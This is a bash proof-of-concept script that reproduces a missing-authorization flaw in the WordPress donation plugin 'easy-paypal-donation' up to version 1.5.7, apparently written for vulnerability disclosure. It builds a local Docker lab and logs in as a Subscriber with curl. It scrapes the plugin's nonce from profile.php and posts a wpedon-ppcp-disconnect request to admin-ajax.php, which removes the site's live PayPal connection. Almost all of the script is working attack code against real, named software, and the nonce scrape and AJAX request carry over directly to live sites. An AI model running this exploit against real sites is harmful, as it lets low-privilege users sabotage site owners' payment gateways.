#!/usr/bin/env bash
# PoC — Missing Authorization (CWE-862) in "Accept Donations with PayPal
# & Stripe" (slug: easy-paypal-donation) <= 1.5.7.
#
# A logged-in Subscriber (the lowest WordPress role) can call the
# plugin's PayPal Commerce Platform (PPCP) AJAX handlers
# (wpedon-ppcp-disconnect, wpedon-ppcp-payment-capture,
# wpedon-ppcp-onboarding-start) because those handlers verify only a
# nonce, never current_user_can(). This script spins up a disposable
# WordPress install, activates the real plugin from wordpress.org,
# creates a Subscriber account, and shows that account disconnecting
# the site's live PayPal connection end-to-end.
#
# Usage: ./reproduce.sh
# Requires: docker, docker compose, curl. Everything runs on
# 127.0.0.1:8080 only — nothing is exposed to the network, and the
# plugin's own outbound call to its backend is intercepted locally (see
# mu-plugins/00-lab-ppcp-intercept.php) so no real third-party traffic
# ever leaves this machine.

set -euo pipefail
cd "$(dirname "$0")"

PLUGIN_SLUG="easy-paypal-donation"
PLUGIN_VERSION="1.5.7"
SITE_URL="http://127.0.0.1:8080"
COOKIES="$(mktemp)"
PROFILE_HTML="$(mktemp)"

wpcli() { docker compose run --rm -T wpcli "$@"; }

echo "==> starting WordPress + MariaDB (127.0.0.1:8080 only)..."
docker compose up -d

echo "==> waiting for the database..."
until wpcli db check >/dev/null 2>&1; do sleep 2; done

if wpcli core is-installed >/dev/null 2>&1; then
  echo "==> WordPress already installed."
else
  echo "==> installing WordPress..."
  wpcli core install \
    --url="$SITE_URL" \
    --title="PoC - easy-paypal-donation missing authorization" \
    --admin_user=admin \
    --admin_password=admin-poc-pw \
    --admin_email=admin@poc.local \
    --skip-email
fi

echo "==> installing the real, current plugin from wordpress.org (v${PLUGIN_VERSION})..."
wpcli plugin install "$PLUGIN_SLUG" --version="$PLUGIN_VERSION" --activate --force

echo "==> creating the Subscriber account used for the attack (sub / sub-poc-pw)..."
wpcli user get sub >/dev/null 2>&1 || \
  wpcli user create sub sub@poc.local --role=subscriber --user_pass=sub-poc-pw
echo "    confirmed role: $(wpcli user get sub --field=roles 2>/dev/null | tail -1)"

echo "==> seeding a fake 'live' PayPal connection so there is something real to remove..."
wpcli eval '
$options = get_option("wpedon_settings");
$options["mode"] = "2"; // 2 = live mode (1 = sandbox), per the plugin own convention
$options["ppcp_onboarding"]["live"] = [
  "timestamp"   => time(),
  "tracking_id" => "POC-TRACK-123",
  "seller_id"   => "POCSELLERID",
  "connected"   => true,
];
update_option("wpedon_settings", $options);
echo "done.\n";
'

echo
echo "==================================================================="
echo " BEFORE the attack — the site has a live PayPal connection:"
echo "==================================================================="
wpcli eval 'echo json_encode(get_option("wpedon_settings")["ppcp_onboarding"]) . "\n";'

echo
echo "==> logging in over HTTP as the Subscriber (real session, no admin, no shell access to WordPress — only the login endpoint)..."
curl -s -c "$COOKIES" -b "$COOKIES" \
  -d 'log=sub&pwd=sub-poc-pw&wp-submit=Log+In&redirect_to=' \
  -d 'testcookie=1' \
  "$SITE_URL/wp-login.php" -o /dev/null

echo "==> as the Subscriber, loading a page every logged-in user can reach (profile.php) just to pick up the ambient nonce the plugin hands out to anyone logged in..."
curl -s -b "$COOKIES" "$SITE_URL/wp-admin/profile.php" -o "$PROFILE_HTML"
NONCE=$(grep -o 'wpedon = {[^}]*}' "$PROFILE_HTML" | grep -o '"nonce":"[a-f0-9]*"' | head -1 | cut -d'"' -f4)
if [ -z "$NONCE" ]; then
  echo "!! could not extract the nonce — dumping profile.html for inspection: $PROFILE_HTML"
  exit 1
fi
echo "    nonce obtained as Subscriber: $NONCE"

echo
echo "==================================================================="
echo " ATTACK — the Subscriber account disconnects the site's live"
echo " PayPal connection (no current_user_can() check in the handler):"
echo "==================================================================="
curl -s -b "$COOKIES" -X POST "$SITE_URL/wp-admin/admin-ajax.php" \
  --data-urlencode "action=wpedon-ppcp-disconnect" \
  --data-urlencode "button_id=general" \
  --data-urlencode "nonce=$NONCE" | head -c 200
echo
echo "..."

echo
echo "==================================================================="
echo " AFTER the attack — the live connection is gone:"
echo "==================================================================="
wpcli eval 'echo json_encode(get_option("wpedon_settings")["ppcp_onboarding"]) . "\n";'

echo
echo "Done. The account used above (sub) is a Subscriber — WordPress's"
echo "lowest role, normally only able to edit its own profile and write"
echo "comments. It just disabled the site's live payment gateway."

rm -f "$COOKIES" "$PROFILE_HTML"
